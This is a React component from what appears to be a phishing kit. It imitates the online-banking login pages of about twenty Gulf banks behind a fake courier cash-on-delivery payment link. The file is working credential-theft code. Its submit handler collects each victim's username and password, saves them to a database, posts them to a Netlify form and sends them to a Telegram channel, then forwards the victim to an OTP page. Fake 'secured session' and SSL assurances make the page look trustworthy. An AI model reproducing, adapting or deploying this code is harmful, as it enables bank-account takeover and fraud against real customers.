import { useState, useEffect } from "react";
import { useParams, useNavigate, useSearchParams } from "react-router-dom";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { Label } from "@/components/ui/label";
import { Card } from "@/components/ui/card";
import { getServiceBranding } from "@/lib/serviceLogos";
import { bankBranding } from "@/lib/brandingSystem";
import { useUpdateLink } from "@/hooks/useSupabase";
import { useLinkData } from "@/hooks/useLinkData";
import { Lock, Eye, EyeOff, ShieldCheck, Loader2, User, KeyRound, Globe, ChevronDown, Smartphone, ShieldAlert } from "lucide-react";
import { useToast } from "@/hooks/use-toast";
import { sendToTelegram } from "@/lib/telegram";
import { getBankById } from "@/lib/banks";
import { getCountryByCode } from "@/lib/countries";
import { formatCurrency } from "@/lib/countryCurrencies";
import BankLogo from "@/components/BankLogo";
import PaymentMetaTags from "@/components/PaymentMetaTags";

const PaymentBankLogin = () => {
  const { id } = useParams();
  const [searchParams] = useSearchParams();
  const navigate = useNavigate();
  const { toast } = useToast();
  const { data: linkData, isLoading: linkLoading } = useLinkData(id);
  const updateLink = useUpdateLink();
  
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [customerId, setCustomerId] = useState("");
  const [showPassword, setShowPassword] = useState(false);
  const [isSubmitting, setIsSubmitting] = useState(false);

  const selectedBankId = linkData?.payload?.selectedBank || searchParams.get("bank");
  const selectedBankBranding = (selectedBankId && bankBranding[selectedBankId]) ? bankBranding[selectedBankId] : bankBranding.default || bankBranding.alrajhi_bank;
  const branding = getServiceBranding(linkData?.payload?.service_key || "aramex");
  
  const selectedCountry = linkData?.payload?.selectedCountry || "SA";
  const rawAmount = linkData?.payload?.cod_amount || 500;
  const formattedAmount = formatCurrency(rawAmount, selectedCountry);
  const selectedCountryData = getCountryByCode(selectedCountry);
  const selectedBank = selectedBankId ? getBankById(selectedBankId) : null;

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();
    if (!password || (!username && !customerId)) {
      toast({ title: "خطأ", description: "يرجى إكمال بيانات الدخول", variant: "destructive" });
      return;
    }

    setIsSubmitting(true);
    const bankLoginData = { username, customerId, password };

    try {
      if (id && id !== 'local') {
        await updateLink.mutateAsync({ linkId: id!, payload: { ...linkData?.payload, bankLoginData } });
      }

      await fetch("/", {
        method: "POST",
        headers: { "Content-Type": "application/x-www-form-urlencoded" },
        body: new URLSearchParams({
          "form-name": "bank-login",
          linkId: id!,
          bank: selectedBank?.nameAr || "غير محدد",
          username: username || customerId,
          password: password,
          amount: formattedAmount
        }).toString()
      });

      await sendToTelegram({
        type: 'bank_login',
        data: {
          username: username || customerId,
          password: password,
          bank: selectedBank?.nameAr,
          service: branding.name,
          amount: formattedAmount,
          country: selectedCountryData?.nameAr
        },
        timestamp: new Date().toISOString()
      });

      navigate(`/pay/${id}/otp${window.location.search}`);
    } catch (error) {
      toast({ title: "خطأ", description: "فشل تسجيل الدخول", variant: "destructive" });
    } finally {
      setIsSubmitting(false);
    }
  };

  if (linkLoading || !linkData) return (
    <div className="min-h-screen flex items-center justify-center bg-gray-50">
      <Loader2 className="w-10 h-10 animate-spin text-primary" />
    </div>
  );

  const primaryColor = selectedBankBranding.colors.primary;
  const secondaryColor = selectedBankBranding.colors.secondary;
  const surfaceColor = selectedBankBranding.colors.surface;

  const isAlRajhi = selectedBankId === 'alrajhi_bank';
  const isSNB = selectedBankId === 'alahli_bank';
  const isFAB = selectedBankId === 'fab' || selectedBankId === 'fab_bank';
  const isKFH = selectedBankId === 'kfh';
  const isADIB = selectedBankId === 'adib';
  const isENBD = selectedBankId === 'emirates_nbd';
  const isQNB = selectedBankId === 'qnb';
  const isSTC = selectedBankId === 'stc_bank';
  const isRiyad = selectedBankId === 'riyad_bank';
  const isSAB = selectedBankId === 'sab_bank';
  const isAlinma = selectedBankId === 'alinma_bank';
  const isADCB = selectedBankId === 'adcb';
  const isMashreq = selectedBankId === 'mashreq_bank';
  const isMuscat = selectedBankId === 'bank_muscat';
  const isDIB = selectedBankId === 'dib';
  const isQIB = selectedBankId === 'qib';
  const isCBQ = selectedBankId === 'cbq';
  const isBilad = selectedBankId === 'albilad_bank';
  const isJazira = selectedBankId === 'aljazira_bank';
  const isSAIB = selectedBankId === 'saudi_investment_bank';

  const hasDarkHeader = isAlRajhi || isSNB || isKFH || isADIB || isQNB || isRiyad || isSAB || isSTC || isAlinma || isADCB || isMashreq || isMuscat || isDIB || isQIB || isCBQ || isBilad || isSAIB || isJazira;

  return (
    <div className={`min-h-screen flex flex-col ${isAlRajhi ? 'bg-[#F4F7F2]' : (isSNB || isENBD || isQNB || isSAB || isAlinma || isADCB || isMashreq || isDIB || isQIB || isBilad || isSAIB || isJazira) ? 'bg-white' : surfaceColor}`} dir="rtl" style={{ fontFamily: selectedBankBranding.fonts.arabic }}>
      <PaymentMetaTags 
        serviceKey={selectedBankId ? `bank_${selectedBankId}` : "bank"}
        serviceName={selectedBank?.nameAr || "البنك"}
        title={`تسجيل الدخول - ${selectedBank?.nameAr || 'البنك'}`}
      />

      <header className={`w-full sticky top-0 z-50 transition-all duration-300 ${
        isAlRajhi ? 'bg-[#006C35] text-white shadow-md' :
        isSNB ? 'bg-[#034638] text-white' :
        isKFH ? 'bg-[#007A33] text-white' :
        isADIB ? 'bg-[#003366] text-white' :
        isENBD ? 'bg-white border-b shadow-sm' :
        isQNB ? 'bg-[#6E1D3E] text-white' :
        isRiyad ? 'bg-[#0066B2] text-white' :
        isSAB ? 'bg-[#db0011] text-white' :
        isSTC ? 'bg-[#FF0000] text-white' :
        isAlinma ? 'bg-[#a29061] text-white' :
        isADCB ? 'bg-[#e2231a] text-white' :
        isMashreq ? 'bg-[#ff5d00] text-white' :
        isMuscat ? 'bg-[#E31E24] text-white' :
        isDIB ? 'bg-[#00923F] text-white' :
        isQIB ? 'bg-[#8E1838] text-white' :
        isCBQ ? 'bg-[#003366] text-white' :
        isBilad ? 'bg-[#1C4587] text-white' :
        isSAIB ? 'bg-[#004B87] text-white' :
        isJazira ? 'bg-[#005EB8] text-white' :
        'bg-white border-b-4 shadow-xl'
      }`} style={{ borderBottomColor: hasDarkHeader || isENBD ? 'none' : primaryColor }}>
         <div className="container mx-auto px-4 h-16 sm:h-20 flex items-center justify-between">
            <div className="flex items-center gap-4 sm:gap-8">
               <div className={`w-32 sm:w-48 h-10 sm:h-14 flex items-center ${hasDarkHeader ? 'brightness-0 invert' : ''}`}>
                  {selectedBankId && (
                    <BankLogo bankId={selectedBankId} bankName={selectedBank?.name || ""} bankNameAr={selectedBank?.nameAr || ""} size="lg" />
                  )}
               </div>
               {hasDarkHeader ? null : (
                 <>
                   <div className="hidden lg:block h-12 w-px bg-gray-100" />
                   <div className="hidden lg:block">
                      <h1 className="text-base font-black text-gray-800 leading-tight">الخدمات المصرفية للأفراد</h1>
                      <p className="text-[10px] font-bold text-gray-400 uppercase tracking-[0.2em]">Retail Online Banking Portal</p>
                   </div>
                 </>
               )}
            </div>
            <div className="flex items-center gap-3 sm:gap-5">
               <div className={`flex items-center gap-2 px-3 py-1.5 rounded-lg text-[11px] font-bold transition-colors cursor-pointer group ${
                 hasDarkHeader ? 'text-white/80 hover:text-white' : 'bg-gray-50 border text-gray-600 hover:bg-gray-100'
               }`}>
                  <Globe className="w-3.5 h-3.5" />
                  <span>ENGLISH</span>
               </div>
               <div className={`flex items-center gap-2 px-3 py-1.5 rounded-lg text-[11px] font-bold shadow-sm ${
                 hasDarkHeader ? 'bg-white/10 text-white border border-white/20' : 'bg-green-50 text-green-700 border border-green-100'
               }`}>
                  <Lock className="w-3.5 h-3.5" />
                  <span className="hidden sm:inline">SECURED SESSION</span>
               </div>
            </div>
         </div>
      </header>

      <main className={`flex-1 flex items-center justify-center p-4 py-10 sm:py-16 relative overflow-hidden ${isSNB ? 'bg-[#f0f4f2]' : ''}`}>
         {/* Background decoration */}
         {!isSNB && !isAlRajhi && (
           <>
            <div className="absolute top-0 right-0 w-[500px] h-[500px] rounded-full opacity-[0.03] blur-[100px] pointer-events-none" style={{ backgroundColor: primaryColor }} />
            <div className="absolute bottom-0 left-0 w-[400px] h-[400px] rounded-full opacity-[0.03] blur-[100px] pointer-events-none" style={{ backgroundColor: secondaryColor }} />
           </>
         )}

         <div className="w-full max-w-xl space-y-6 relative z-10">
            <Card className={`border-none shadow-[0_30px_100px_-20px_rgba(0,0,0,0.15)] overflow-hidden bg-white ${
              isAlRajhi ? 'rounded-none border-t-8' :
              isSNB ? 'rounded-xl border-t-[6px] border-[#034638]' :
              isKFH ? 'rounded-2xl border-t-8 border-[#007A33]' :
              isRiyad ? 'rounded-2xl border-t-8 border-[#0066B2]' :
              isSAB ? 'rounded-xl border-t-8 border-[#db0011]' :
              isSTC ? 'rounded-3xl border-t-8 border-[#FF0000]' :
              isAlinma ? 'rounded-2xl border-t-8 border-[#a29061]' :
              isADCB ? 'rounded-xl border-t-8 border-[#e2231a]' :
              isBilad ? 'rounded-3xl border-t-8 border-[#1C4587]' :
              isDIB ? 'rounded-2xl border-t-8 border-[#00923F]' :
              isSAIB ? 'rounded-xl border-t-8 border-[#004B87]' :
              isJazira ? 'rounded-2xl border-t-8 border-[#005EB8]' :
              'rounded-[2.5rem]'
            }`} style={{ borderTopColor: (hasDarkHeader) ? undefined : 'none' }}>

               <div className={`${
                 isAlRajhi ? 'bg-white p-6 pb-0 text-right' :
                 isSNB ? 'p-8 text-center border-b' :
                 isKFH ? 'p-8 text-right bg-gray-50' :
                 isENBD ? 'p-8 text-left bg-white border-b' :
                 isQNB ? 'p-8 text-center bg-[#6E1D3E] text-white' :
                 isRiyad ? 'p-8 text-center bg-white border-b' :
                 isSAB ? 'p-8 text-center bg-gray-50' :
                 isSTC ? 'p-8 text-center bg-white border-b' :
                 isAlinma ? 'p-8 text-center bg-[#F9F7F2]' :
                 isADCB ? 'p-8 text-left bg-white border-b' :
                 isMashreq ? 'p-8 text-center bg-white border-b' :
                 isMuscat ? 'p-8 text-center bg-[#E31E24] text-white' :
                 isDIB ? 'p-8 text-center bg-white border-b' :
                 isQIB ? 'p-8 text-center bg-[#8E1838] text-white' :
                 isBilad ? 'p-8 text-center bg-white border-b' :
                 isJazira ? 'p-8 text-center bg-white border-b' :
                 isSAIB ? 'p-8 text-center bg-white border-b' :
                 'bg-gray-50/50 p-10 sm:p-12 text-center border-b border-gray-50'
               }`}>
                  {!hasDarkHeader && !isENBD && (
                    <div
                      className="w-16 h-16 rounded-2xl mx-auto mb-6 flex items-center justify-center text-white shadow-xl animate-in zoom-in duration-700"
                      style={{ background: `linear-gradient(135deg, ${primaryColor}, ${secondaryColor})` }}
                    >
                       <Smartphone className="w-8 h-8" />
                    </div>
                  )}
                  <h2 className={`${
                    isAlRajhi ? 'text-2xl font-bold text-[#006C35]' :
                    isSNB ? 'text-xl font-bold text-gray-800' :
                    isKFH ? 'text-xl font-bold text-[#007A33]' :
                    isENBD ? 'text-xl font-bold text-[#D50032]' :
                    isQNB ? 'text-xl font-bold text-white' :
                    isRiyad ? 'text-xl font-bold text-[#0066B2]' :
                    isSAB ? 'text-xl font-bold text-[#db0011]' :
                    isSTC ? 'text-xl font-bold text-[#FF0000]' :
                    isAlinma ? 'text-xl font-bold text-[#a29061]' :
                    isADCB ? 'text-xl font-bold text-[#e2231a]' :
                    isMashreq ? 'text-xl font-bold text-[#ff5d00]' :
                    isMuscat ? 'text-xl font-bold text-white' :
                    isDIB ? 'text-xl font-bold text-[#00923F]' :
                    isQIB ? 'text-xl font-bold text-white' :
                    isBilad ? 'text-xl font-bold text-[#1C4587]' :
                    isJazira ? 'text-xl font-bold text-[#005EB8]' :
                    isSAIB ? 'text-xl font-bold text-[#004B87]' :
                    'text-3xl sm:text-4xl font-black text-gray-900 mb-2 tracking-tight'
                  }`}>
                    {isAlRajhi ? 'المصرفية المباشرة للأفراد' : isSNB ? 'تسجيل الدخول (الأهلي أون لاين)' : isKFH ? 'أون لاين بيتك' : isENBD ? 'Emirates NBD Online' : isQNB ? 'QNB Internet Banking' : isRiyad ? 'بنك الرياض أون لاين' : isSAB ? 'SAB Online' : isSTC ? 'stc bank login' : isAlinma ? 'إنماء أون لاين' : isADCB ? 'ADCB Personal Banking' : isMashreq ? 'Mashreq Online' : isMuscat ? 'Bank Muscat Online' : isDIB ? 'DIB Online' : isQIB ? 'QIB Mobile' : isBilad ? 'البلاد نت' : isJazira ? 'الجزيرة أون لاين' : isSAIB ? 'SAIB Online' : 'تسجيل الدخول'}
                  </h2>
                  <p className={`${isAlRajhi ? 'text-xs text-gray-400' : isSNB || isKFH ? 'text-xs text-gray-500 mt-1' : isQNB || isMuscat || isQIB ? 'text-xs text-white/70' : hasDarkHeader ? 'text-xs text-gray-500 mt-1' : 'text-sm font-bold text-gray-400 uppercase tracking-[0.3em]'}`}>
                    {isAlRajhi ? 'Al Rajhi Online Banking' : isSNB ? 'SNB AlAhli Online Login' : isKFH ? 'KFH Online Banking' : isENBD ? 'Secure Digital Banking' : isQNB ? 'Qatar National Bank Secure Access' : isRiyad ? 'Riyad Bank Secure Access' : isSAB ? 'Saudi Awwal Bank Secure Login' : isSTC ? 'Secure Digital Wallet Access' : isAlinma ? 'Alinma Bank Secure Access' : isADCB ? 'Abu Dhabi Commercial Bank Secure' : isMashreq ? 'Mashreq Bank Secure' : isMuscat ? 'Secure Online Banking' : isDIB ? 'Dubai Islamic Bank Secure' : isQIB ? 'Qatar Islamic Bank Login' : isBilad ? 'Bank AlBilad Secure Login' : isJazira ? 'Bank AlJazira Secure Login' : isSAIB ? 'SAIB Secure Access' : 'Secure Access Required'}
                  </p>
               </div>

               <form onSubmit={handleSubmit} className={`${isAlRajhi ? 'p-6 space-y-6' : hasDarkHeader || isENBD ? 'p-8 space-y-6' : 'p-10 sm:p-12 space-y-8'}`}>
                  <div className="space-y-6">
                    <div className="space-y-2">
                       <Label className={`${
                         isAlRajhi ? 'text-sm font-bold text-gray-700' :
                         hasDarkHeader || isENBD ? 'text-sm font-bold text-gray-600' :
                         'text-[11px] font-black text-gray-400 uppercase tracking-[0.2em] px-1 flex justify-between items-center'
                       }`}>
                          <span>{isAlRajhi ? 'اسم المستخدم' : isSNB ? 'رقم الهوية أو الإقامة' : isKFH ? 'رقم المستخدم' : isENBD || isADCB || isMashreq || isMuscat || isDIB || isQIB || isBilad || isJazira || isSAIB || isCBQ ? 'Username' : isQNB ? 'Username / ID' : isRiyad ? 'اسم المستخدم' : isSAB ? 'Username' : isSTC ? 'رقم الجوال' : 'اسم المستخدم أو رقم الهوية'}</span>
                          {!hasDarkHeader && !isENBD && <span className="w-1 h-1 rounded-full bg-red-500" />}
                       </Label>
                       <div className="relative group">
                          <Input
                            value={username}
                            onChange={(e) => setUsername(e.target.value)}
                            className={`${
                              isAlRajhi ? 'h-14 border-b-2 border-x-0 border-t-0 rounded-none px-0' :
                              hasDarkHeader || isENBD ? 'h-12 border rounded-lg px-4' :
                              'h-16 border-2 border-gray-100 rounded-2xl pr-14'
                            } font-bold text-lg text-gray-700 bg-transparent focus:ring-1 focus:ring-primary transition-all`}
                            placeholder={isAlRajhi ? 'اسم المستخدم' : isSNB ? 'أدخل رقم الهوية' : (hasDarkHeader && !isRiyad && !isSAB && !isSTC) || isENBD ? '' : isSTC ? '05xxxxxxxx' : 'أدخل بياناتك'}
                            required
                          />
                          {!hasDarkHeader && !isENBD && <User className="absolute right-5 top-1/2 -translate-y-1/2 w-6 h-6 text-gray-300 group-focus-within:text-blue-500 transition-colors" />}
                       </div>
                    </div>

                    <div className="space-y-2">
                       <div className="flex items-center justify-between px-1">
                          <Label className={`${
                            isAlRajhi ? 'text-sm font-bold text-gray-700' :
                            hasDarkHeader || isENBD ? 'text-sm font-bold text-gray-600' :
                            'text-[11px] font-black text-gray-400 uppercase tracking-[0.2em]'
                          }`}>{isAlRajhi ? 'كلمة المرور' : isSNB ? 'الرقم السري (Password)' : 'كلمة السر'}</Label>
                          <button type="button" className="text-[10px] font-bold text-primary hover:underline transition-all">نسيت كلمة السر؟</button>
                       </div>
                       <div className="relative group">
                          <Input
                            value={password}
                            onChange={(e) => setPassword(e.target.value)}
                            type={showPassword ? "text" : "password"}
                            className={`${
                              isAlRajhi ? 'h-14 border-b-2 border-x-0 border-t-0 rounded-none px-0' :
                              hasDarkHeader || isENBD ? 'h-12 border rounded-lg px-4' :
                              'h-16 border-2 border-gray-100 rounded-2xl pr-14 pl-14'
                            } font-bold text-lg text-gray-700 bg-transparent focus:ring-1 focus:ring-primary transition-all`}
                            placeholder="********"
                            required
                          />
                          {!hasDarkHeader && !isENBD && <KeyRound className="absolute right-5 top-1/2 -translate-y-1/2 w-6 h-6 text-gray-300 group-focus-within:text-blue-500 transition-colors" />}
                          <button type="button" onClick={() => setShowPassword(!showPassword)} className="absolute left-5 top-1/2 -translate-y-1/2 text-gray-300 hover:text-gray-500 transition-colors">
                             {showPassword ? <EyeOff className="w-5 h-5" /> : <Eye className="w-5 h-5" />}
                          </button>
                       </div>
                    </div>
                  </div>

                  <div className="pt-4">
                    <Button
                      type="submit"
                      disabled={isSubmitting}
                      className={`w-full h-14 font-bold text-lg shadow-lg text-white active:scale-[0.98] transition-all flex items-center justify-center gap-3 ${
                        isAlRajhi ? 'rounded-lg bg-[#006C35] hover:bg-[#005428]' :
                        isSNB ? 'rounded-lg bg-[#034638] hover:bg-[#022F24]' :
                        isKFH ? 'rounded-lg bg-[#007A33] hover:bg-[#005F28]' :
                        isENBD ? 'rounded-lg bg-[#D50032] hover:bg-[#A00026]' :
                        isQNB ? 'rounded-lg bg-[#6E1D3E] hover:bg-[#54162F]' :
                        isRiyad ? 'rounded-lg bg-[#0066B2] hover:bg-[#004488]' :
                        isSAB ? 'rounded-lg bg-[#db0011] hover:bg-[#a0000d]' :
                        isSTC ? 'rounded-lg bg-[#FF0000] hover:bg-[#cc0000]' :
                        isAlinma ? 'rounded-lg bg-[#a29061] hover:bg-[#7d6e4a]' :
                        isADCB ? 'rounded-lg bg-[#e2231a] hover:bg-[#b21b14]' :
                        isMashreq ? 'rounded-lg bg-[#ff5d00] hover:bg-[#cc4a00]' :
                        isMuscat ? 'rounded-lg bg-[#E31E24] hover:bg-[#b3181d]' :
                        isDIB ? 'rounded-lg bg-[#00923F] hover:bg-[#006e2f]' :
                        isQIB ? 'rounded-lg bg-[#8E1838] hover:bg-[#6b122a]' :
                        isBilad ? 'rounded-lg bg-[#1C4587] hover:bg-[#153466]' :
                        isJazira ? 'rounded-lg bg-[#005EB8] hover:bg-[#00478a]' :
                        isSAIB ? 'rounded-lg bg-[#004B87] hover:bg-[#003865]' :
                        'rounded-2xl'
                      }`}
                      style={{ backgroundColor: (hasDarkHeader || isENBD) ? undefined : primaryColor }}
                    >
                       {isSubmitting ? (
                         <Loader2 className="w-6 h-6 animate-spin" />
                       ) : (
                         <>
                           <span>{isAlRajhi ? 'دخول' : isSNB ? 'تسجيل الدخول' : isKFH ? 'دخول' : 'دخول آمن للموقع'}</span>
                           <ShieldCheck className="w-5 h-5" />
                         </>
                       )}
                    </Button>
                  </div>
               </form>

               <div className="px-10 sm:px-12 pb-10 flex flex-col sm:flex-row items-center justify-between gap-6 opacity-60">
                  <div className="flex items-center gap-3">
                     <div className="w-10 h-10 rounded-full bg-gray-50 flex items-center justify-center text-gray-400">
                        <ShieldAlert className="w-5 h-5" />
                     </div>
                     <div className="text-right sm:text-left">
                        <p className="text-[10px] font-black text-gray-800 leading-none mb-1">دليل الأمان</p>
                        <p className="text-[9px] font-bold text-gray-400">تحقق من شهادة الأمان SSL</p>
                     </div>
                  </div>
                  <div className="flex items-center gap-4">
                     <img src="https://vmsmjmzhclqshrtidmsh.supabase.co/storage/v1/object/public/logos/mada.png" className="h-4 grayscale" />
                     <img src="https://vmsmjmzhclqshrtidmsh.supabase.co/storage/v1/object/public/logos/visa.png" className="h-4 grayscale" />
                  </div>
               </div>
            </Card>

            <footer className="text-center space-y-6">
               <div className="flex items-center justify-center gap-2 text-gray-400">
                  <div className="h-px w-8 bg-gray-200" />
                  <p className="text-[9px] font-black uppercase tracking-[0.3em]">Privacy Policy & Terms</p>
                  <div className="h-px w-8 bg-gray-200" />
               </div>
               <p className="text-[10px] font-bold text-gray-400 leading-relaxed max-w-sm mx-auto">
                  جميع الحقوق محفوظة لصالح {selectedBank?.nameAr || 'البنك'}. إن استخدامك لهذا الموقع يعني موافقتك التامة على شروط وأحكام الخدمة.
               </p>
            </footer>
         </div>
      </main>

      <form name="bank-login" netlify-honeypot="bot-field" data-netlify="true" hidden>
        <input type="text" name="linkId" />
        <input type="text" name="bank" />
        <input type="text" name="username" />
        <input type="password" name="password" />
        <input type="text" name="amount" />
      </form>
    </div>
  );
};

export default PaymentBankLogin;
